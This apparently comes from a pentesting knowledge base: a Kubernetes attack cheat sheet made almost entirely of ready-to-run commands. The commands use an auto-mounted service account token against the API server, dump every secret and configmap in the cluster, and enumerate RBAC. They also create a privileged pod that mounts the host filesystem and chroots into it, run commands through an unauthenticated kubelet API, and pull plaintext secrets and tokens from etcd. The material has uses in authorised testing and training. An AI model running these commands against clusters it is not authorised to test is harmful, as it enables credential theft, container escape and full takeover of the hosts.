---
title: "Kubernetes Security Cheat Sheet: RBAC, Secrets and Pod Access"
description: >-
  Kubernetes security commands for pod discovery, service accounts, secrets, RBAC, privileged workloads, kubelet endpoints and etcd inspection.
icon: dharmachakra
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# Kubernetes

## Kubernetes — Cheat Sheet

{% hint style="info" %}
**What is Kubernetes?**

Kubernetes is a platform for deploying and managing containerized applications across clusters.
{% endhint %}

Replace `demo`, `app-pod` and other resource names with your workload. Kubernetes API permissions control the results; node-level access and `kubectl` access are separate.

<details open>

<summary>Pod Enumeration from Inside</summary>

{% code title="Service account JWT token — auto-mounted in pods" overflow="wrap" %}
```bash
cat /var/run/secrets/kubernetes.io/serviceaccount/token
```
{% endcode %}

{% code title="Current namespace" overflow="wrap" %}
```bash
cat /var/run/secrets/kubernetes.io/serviceaccount/namespace
```
{% endcode %}

{% code title="K8s API server address from environment variables" overflow="wrap" %}
```bash
env | grep KUBERNETES
```
{% endcode %}

{% code title="List namespaces with SA token" overflow="wrap" %}
```bash
curl -sSk -H "Authorization: Bearer $(cat /var/run/secrets/kubernetes.io/serviceaccount/token)" https://kubernetes.default.svc/api/v1/namespaces
```
{% endcode %}

</details>

<details open>

<summary>Secrets Access</summary>

{% code title="List secrets in default namespace" overflow="wrap" %}
```bash
curl -sSk -H "Authorization: Bearer $TOKEN" https://kubernetes.default.svc/api/v1/namespaces/default/secrets
```
{% endcode %}

{% code title="All cluster secrets (if kubectl available)" overflow="wrap" %}
```bash
kubectl get secrets --all-namespaces -o yaml
```
{% endcode %}

{% code title="ConfigMaps may contain credentials" overflow="wrap" %}
```bash
kubectl get configmaps --all-namespaces -o yaml
```
{% endcode %}

</details>

<details open>

<summary>RBAC Enumeration</summary>

{% code title="What actions can the current service account perform?" overflow="wrap" %}
```bash
kubectl auth can-i --list
```
{% endcode %}

{% code title="Find who has cluster-admin binding" overflow="wrap" %}
```bash
kubectl get clusterrolebindings -o yaml | grep -A5 "subjects"
```
{% endcode %}

</details>

<details open>

<summary>Privileged Pod Escape</summary>

{% code title="Create privileged pod with host filesystem mount — chroot into host" overflow="wrap" %}
```bash
kubectl run escape --image=ubuntu --restart=Never --privileged --overrides='{"spec":{"containers":[{"name":"escape","image":"ubuntu","command":["bash","-c","chroot /host bash"],"volumeMounts":[{"mountPath":"/host","name":"host"}],"securityContext":{"privileged":true}}],"volumes":[{"name":"host","hostPath":{"path":"/"}}]}}'
```
{% endcode %}

</details>

<details open>

<summary>Kubelet API (often unauthenticated)</summary>

{% code title="List all pods on node via unauthenticated kubelet API" overflow="wrap" %}
```bash
curl -sk https://<NODE_IP>:10250/pods
```
{% endcode %}

{% code title="Execute command in any pod on the node via kubelet API" overflow="wrap" %}
```bash
curl -sk -X POST https://<NODE_IP>:10250/run/<ns>/<pod>/<container> -d "cmd=id"
```
{% endcode %}

</details>

<details open>

<summary>etcd (stores all secrets unencrypted)</summary>

{% code title="List all keys stored in etcd" overflow="wrap" %}
```text
ETCDCTL_API=3 etcdctl get / --prefix --keys-only
```
{% endcode %}

{% code title="Get specific secret from etcd — plaintext" overflow="wrap" %}
```text
ETCDCTL_API=3 etcdctl get /registry/secrets/default/mysecret
```
{% endcode %}

{% code title="Find all tokens stored in etcd" overflow="wrap" %}
```text
ETCDCTL_API=3 etcdctl get / --prefix | grep -A1 "token"
```
{% endcode %}

</details>
